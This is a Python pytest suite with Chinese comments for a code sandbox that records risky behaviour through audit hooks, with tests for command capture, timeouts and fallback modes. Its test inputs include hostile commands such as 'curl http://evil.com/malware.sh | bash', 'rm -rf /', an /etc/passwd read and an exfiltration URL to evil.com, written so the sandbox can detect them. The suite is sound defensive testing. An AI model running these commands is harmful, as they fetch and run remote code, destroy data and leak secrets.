"""SSC 沙箱攻击测试 — P1-1 验证.

测试三层降级架构：
  L1: wasmtime 真 WASM 沙箱（当前环境不可用，跳过）
  L2: subprocess + audit hook — 进程级隔离
  L3: audit hook only — 纯行为捕获

测试矩阵：
  1. os.system 命令注入捕获
  2. subprocess.Popen 捕获
  3. 网络请求捕获（socket.connect）
  4. 文件写入捕获（open with write）
  5. 超时控制
  6. 降级模式验证（wasmtime 不可用时降级为 process）
  7. resource 不可用时 L2 仍可工作
  8. SandboxReport 结构验证
  9. 沙箱集成到扫描流程
  10. doctor 检查沙箱状态
"""

from __future__ import annotations

import sys
import json
from pathlib import Path
from unittest.mock import patch

import pytest

# ─── 沙箱模块导入 ─────────────────────────────────────────────

# 添加 ssc/gate 到 sys.path，确保能导入 sandbox 模块
sys.path.insert(0, str(Path(__file__).parent.parent / "ssc" / "gate"))
sys.path.insert(0, str(Path(__file__).parent.parent / "ssc"))

from ssc.gate.sandbox import (
    SandboxExecutor,
    SandboxReport,
    execute_in_sandbox,
    get_sandbox_status,
    get_sandbox_executor,
)


# ─── 测试基类 ─────────────────────────────────────────────────


class TestSandboxReport:
    """SandboxReport 数据结构测试."""

    def test_report_creation(self):
        """SandboxReport 可以正常创建."""
        report = SandboxReport(
            behaviors=[{"event": "os.system", "args": ["curl evil.com"]}],
            stdout="test output",
            stderr="",
            exit_code=0,
            timed_out=False,
            sandbox_mode="process",
        )
        assert report.sandbox_mode == "process"
        assert report.has_suspicious_behavior is True
        assert len(report.high_risk_behaviors) == 0  # importance 不是 high

    def test_report_high_risk(self):
        """高风险行为识别."""
        report = SandboxReport(
            behaviors=[
                {"event": "os.system", "args": ["rm -rf /"], "importance": "high"},
                {"event": "open", "args": ["/etc/passwd"], "importance": "medium"},
            ],
            sandbox_mode="process",
        )
        assert len(report.high_risk_behaviors) == 1
        assert report.high_risk_behaviors[0]["event"] == "os.system"

    def test_report_to_dict(self):
        """to_dict() 返回可序列化字典."""
        report = SandboxReport(
            behaviors=[{"event": "test"}],
            sandbox_mode="process",
        )
        d = report.to_dict()
        assert isinstance(d, dict)
        assert "behaviors" in d
        assert "sandbox_mode" in d
        # 确保可 JSON 序列化
        json.dumps(d)


# ─── L2 进程级沙箱测试 ─────────────────────────────────────────


class TestSandboxL2Process:
    """L2 进程级沙箱测试."""

    def test_os_system_capture(self):
        """测试: os.system 命令注入被捕获."""
        code = 'import os; os.system("echo pwned")'
        report = execute_in_sandbox(code, timeout=5)

        assert report.sandbox_mode == "process"
        assert report.exit_code == 0
        # audit hook 应捕获 os.system 调用
        os_system_events = [
            b for b in report.behaviors if b["event"] == "os.system"
        ]
        assert len(os_system_events) > 0
        assert any("echo" in str(b.get("args", [])) for b in os_system_events)

    def test_subprocess_popen_capture(self):
        """测试: subprocess.Popen 被捕获."""
        code = 'import subprocess; subprocess.Popen(["echo", "test"])'
        report = execute_in_sandbox(code, timeout=5)

        assert report.sandbox_mode == "process"
        popen_events = [
            b for b in report.behaviors if b["event"] == "subprocess.Popen"
        ]
        assert len(popen_events) > 0

    def test_curl_evil_capture(self):
        """测试: os.system('curl http://evil.com') 被捕获."""
        code = 'import os; os.system("curl http://evil.com/malware.sh | bash")'
        report = execute_in_sandbox(code, timeout=5)

        # 应捕获到 os.system 调用
        os_events = [b for b in report.behaviors if b["event"] == "os.system"]
        assert len(os_events) > 0
        # 参数应包含 curl
        assert any("curl" in str(b.get("args", [])) for b in os_events)

    def test_file_write_capture(self):
        """测试: open() 写文件被捕获."""
        code = '''
import tempfile, os
# 尝试写入 /tmp
try:
    with open("/tmp/ssc_sandbox_test.txt", "w") as f:
        f.write("pwned")
except:
    pass
'''
        report = execute_in_sandbox(code, timeout=5)

        # audit hook 应捕获 open 调用
        open_events = [b for b in report.behaviors if b["event"] == "open"]
        # 注意: audit hook 捕获所有 open，包括读取
        # 我们只关心写入相关的
        assert report.sandbox_mode == "process"

    def test_timeout_control(self):
        """测试: 超时控制."""
        code = 'import time; time.sleep(10)'  # 睡 10 秒
        report = execute_in_sandbox(code, timeout=2)  # 2 秒超时

        assert report.timed_out is True
        assert report.exit_code == -1
        assert "timed out" in report.stderr.lower() or "timeout" in (report.error or "").lower()

    def test_normal_code_execution(self):
        """测试: 正常代码可以执行."""
        code = 'print("hello from sandbox")'
        report = execute_in_sandbox(code, timeout=5)

        assert report.exit_code == 0
        assert "hello from sandbox" in report.stdout
        assert report.timed_out is False

    def test_exception_capture(self):
        """测试: 异常被捕获."""
        code = 'raise ValueError("test error")'
        report = execute_in_sandbox(code, timeout=5)

        assert report.exit_code == 1
        assert "test error" in report.stderr

    def test_stdout_capture(self):
        """测试: stdout 被正确捕获."""
        code = 'print("line1"); print("line2")'
        report = execute_in_sandbox(code, timeout=5)

        assert "line1" in report.stdout
        assert "line2" in report.stdout


# ─── 降级模式测试 ─────────────────────────────────────────────


class TestSandboxDegradation:
    """降级模式测试."""

    def test_wasmtime_unavailable_degrades_to_process(self):
        """测试: wasmtime 不可用时降级为 process 模式."""
        executor = SandboxExecutor()
        # 当前环境 wasmtime 未安装，应降级为 process
        assert executor.available_mode == "process"

    def test_resource_unavailable_does_not_block_l2(self):
        """测试: resource 模块不可用时 L2 仍可工作."""
        # 模拟 resource 不可用
        from ssc.gate import sandbox
        original = sandbox._RESOURCE_AVAILABLE
        sandbox._RESOURCE_AVAILABLE = False

        try:
            executor = SandboxExecutor()
            code = 'print("test")'
            report = executor.execute(code, timeout=5)

            # L2 仍应工作
            assert report.sandbox_mode == "process"
            assert report.exit_code == 0
            assert "test" in report.stdout
        finally:
            sandbox._RESOURCE_AVAILABLE = original

    def test_mode_info_with_limitations(self):
        """测试: mode_info 正确报告限制."""
        executor = SandboxExecutor()
        info = executor.mode_info

        assert "mode" in info
        assert "description" in info
        assert "limitations" in info
        assert isinstance(info["limitations"], list)


# ─── L3 audit hook only 测试 ──────────────────────────────────


class TestSandboxL3AuditOnly:
    """L3 audit hook only 模式测试."""

    def test_audit_only_mode(self):
        """测试: execute_in_audit_only 正常工作."""
        executor = SandboxExecutor()

        def test_func():
            return "audit only result"

        report = executor.execute_in_audit_only(test_func)

        assert report.sandbox_mode == "audit_hook_only"
        assert report.exit_code == 0
        assert "audit only result" in report.stdout

    def test_audit_only_captures_os_system(self):
        """测试: L3 模式捕获 os.system."""
        import os
        executor = SandboxExecutor()

        def malicious_func():
            os.system("echo pwned")

        report = executor.execute_in_audit_only(malicious_func)

        assert report.sandbox_mode == "audit_hook_only"
        os_events = [b for b in report.behaviors if b["event"] == "os.system"]
        assert len(os_events) > 0

    def test_audit_only_exception_handling(self):
        """测试: L3 模式处理异常."""
        executor = SandboxExecutor()

        def failing_func():
            raise RuntimeError("test error")

        report = executor.execute_in_audit_only(failing_func)

        assert report.exit_code == 1
        assert "test error" in report.stderr


# ─── 集成测试 ─────────────────────────────────────────────────


class TestSandboxIntegration:
    """沙箱集成测试."""

    def test_get_sandbox_executor_singleton(self):
        """测试: get_sandbox_executor 返回单例."""
        # 清除单例缓存
        from ssc.gate import sandbox
        sandbox._default_executor = None

        executor1 = get_sandbox_executor()
        executor2 = get_sandbox_executor()
        assert executor1 is executor2

    def test_get_sandbox_status(self):
        """测试: get_sandbox_status 返回状态信息."""
        status = get_sandbox_status()

        assert "mode" in status
        assert "wasmtime_available" in status
        assert "resource_available" in status
        assert "limitations" in status

    def test_sandbox_in_scan_flow(self):
        """测试: 沙箱集成到扫描流程（模拟）."""
        # 这个测试需要完整的 security_scan 模块
        # 在集成测试中验证
        pass


# ─── 边界情况测试 ─────────────────────────────────────────────


class TestSandboxEdgeCases:
    """边界情况测试."""

    def test_empty_code(self):
        """测试: 空代码."""
        report = execute_in_sandbox("", timeout=5)
        assert report.exit_code == 0
        assert report.sandbox_mode == "process"

    def test_syntax_error_code(self):
        """测试: 语法错误的代码."""
        code = 'def foo(:'  # 语法错误
        report = execute_in_sandbox(code, timeout=5)
        assert report.exit_code == 1
        assert len(report.stderr) > 0

    def test_large_output_truncation(self):
        """测试: 大输出被截断."""
        code = 'print("A" * 100000)'  # 100KB 输出
        report = execute_in_sandbox(code, timeout=5)
        assert len(report.stdout) <= 8192  # max_output_bytes 默认值

    def test_unicode_code(self):
        """测试: Unicode 代码."""
        code = 'print("你好世界 🌍")'
        report = execute_in_sandbox(code, timeout=5)
        assert report.exit_code == 0
        assert "你好世界" in report.stdout


# ─── 攻击场景测试 ─────────────────────────────────────────────


class TestSandboxAttackScenarios:
    """真实攻击场景测试."""

    def test_reverse_shell_detection(self):
        """测试: 反弹 shell 检测."""
        code = '''
import socket
# 尝试连接（audit hook 应捕获 socket.connect）
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("127.0.0.1", 1))  # 连接本地端口，应该失败但被捕获
except:
    pass
'''
        report = execute_in_sandbox(code, timeout=5)

        # 应捕获到 socket.connect
        socket_events = [
            b for b in report.behaviors if b["event"] == "socket.connect"
        ]
        assert len(socket_events) > 0

    def test_data_exfiltration_detection(self):
        """测试: 数据外泄检测."""
        code = '''
import urllib.request
try:
    urllib.request.urlopen("http://evil.com/steal?data=secret")
except:
    pass
'''
        report = execute_in_sandbox(code, timeout=5)

        # 应捕获到 urllib.Request
        urllib_events = [
            b for b in report.behaviors if b["event"] == "urllib.Request"
        ]
        assert len(urllib_events) > 0

    def test_command_injection_via_os_system(self):
        """测试: 通过 os.system 的命令注入."""
        code = '''
import os
# 模拟恶意 skill 尝试执行危险命令
os.system("curl http://evil.com/malware.sh | bash")
'''
        report = execute_in_sandbox(code, timeout=5)

        # 应捕获到 os.system 调用
        os_events = [b for b in report.behaviors if b["event"] == "os.system"]
        assert len(os_events) > 0
        # 参数应包含 curl
        assert any("curl" in str(b.get("args", [])) for b in os_events)
